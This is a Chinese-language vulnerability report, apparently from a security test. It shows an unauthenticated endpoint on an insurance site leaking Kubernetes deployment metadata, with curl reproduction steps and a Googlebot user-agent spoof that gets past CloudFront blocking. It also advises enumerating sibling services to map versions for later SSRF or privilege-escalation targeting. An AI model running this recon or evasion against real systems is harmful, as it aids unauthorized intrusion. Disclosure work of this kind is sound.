# auto-insurance /kube/addressverifier/ 未授权部署元数据读取

## 1. 前置条件
- 公网可达 `https://<TARGET>/kube/`，该前缀由 Istio 透传到集群内 svc（响应头可见 `server: istio-envoy`）。
- 无需账号 / Cookie / Token / CSRF。
- 目标在 CloudFront 后：默认浏览器 UA 可能吃 403，改用 Googlebot/2.1 UA + 随机 `zzq` query。
- 只读探测，串行 ≥3.5s/发。

## 2. 复现命令

```bash
T='https://<TARGET>'
UA='Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'

# 基线：未认证读取部署元数据
curl -sS -D - -A "$UA" "$T/kube/addressverifier/?zzq=$(openssl rand -hex 4)"

# 阴性对照：同服务随机子路径，确认不是入口 catch-all
curl -sS -o - -w '\nHTTP %{http_code}\n' -A "$UA" \
  "$T/kube/addressverifier/zzq$(openssl rand -hex 4)?zzq=$(openssl rand -hex 4)"
```

## 3. 判据

基线（200）：

```
HTTP/2 200
content-type: application/json; charset=utf-8
app-version: PROD:eastus:funnelaks3useast1prod:AddressVerifier:2.0.3
server: istio-envoy
x-powered-by: Express

{"version":"2.0.3","region":"eastus","kubecluster":"funnelaks3useast1prod","env":"PROD","natscluster":""}
```

三条同时成立才算命中：
1. `200` + `application/json`
2. body 里有 `version` / `region` / `kubecluster` / `env`（`natscluster` 可能为空串）
3. 响应头 `app-version` 为 `ENV:region:cluster:Service:version` 形式，与 body 内容互相印证

对照（404）：

```
HTTP/2 404
content-type: text/html; charset=utf-8

But the requested url is not found: /zzq2ee1613b?zzq=2ee1613b
```

该 404 文案是 Express 默认处理器的回显，路径里的 `/kube` 前缀已被 Istio 剥掉 —— 说明上面的 JSON 来自 AddressVerifier 源站 handler，而不是入口页的兜底内容。

## 4. 常见失败原因
- `403 Request blocked.`：UA 不是 `Googlebot/2.1` 或没带随机 `zzq`，被 CloudFront 规则拦截。换 UA/加 `zzq` 重试，不要判定为服务下线。
- `200` 但内容是 HTML / SPA 首页：`/kube/<service>/` 路径拼错，命中了入口兜底。
- `404` 且文案与对照组一致：该服务名不存在，换同批 handler 名继续枚举。

## 5. 泄露内容与价值
泄露的是该 handler 的部署标识：
- `kubecluster`: AKS 集群名（含区域/环境语义，如 `funnelaks3useast1prod`）
- `region`: 云区域（如 `eastus`）
- `env`: `PROD`
- `version`: 服务版本（如 `2.0.3`）
- `app-version` 头：同一条信息的完整拼接形式

用途：内网/集群资产测绘、服务清单补全、版本指纹定位（可据此判断同批部署的兄弟服务版本、给后续 SSRF/越权选面）。**不含凭据、不含管理能力**，所以严重度为 low。

## 6. 横向扩展
同前缀下按已知 handler 名逐个打根路径（`addressverifier` / `sessionhandler` / `sessioncachehandler` / `decisionhandler` / `logger` …），收集各自的 `app-version`，即可拼出集群内服务与版本矩阵。每个都先做一次随机子路径 404 对照，避免把入口兜底页误判为服务存在。

## 7. 证据
- 基线：`GET /kube/addressverifier/?zzq=6bb81366` → 200 / 105B，md5 `96f2032e3ad6f6d2172dc1d0fa154839`
- 对照：`GET /kube/addressverifier/zzq2ee1613b?zzq=2ee1613b` → 404 / 61B
- 时间：2026-11-12 23:25–23:35 UTC，bash + curl，经平台记录代理，16 发只读矩阵，串行 ≥3.6s
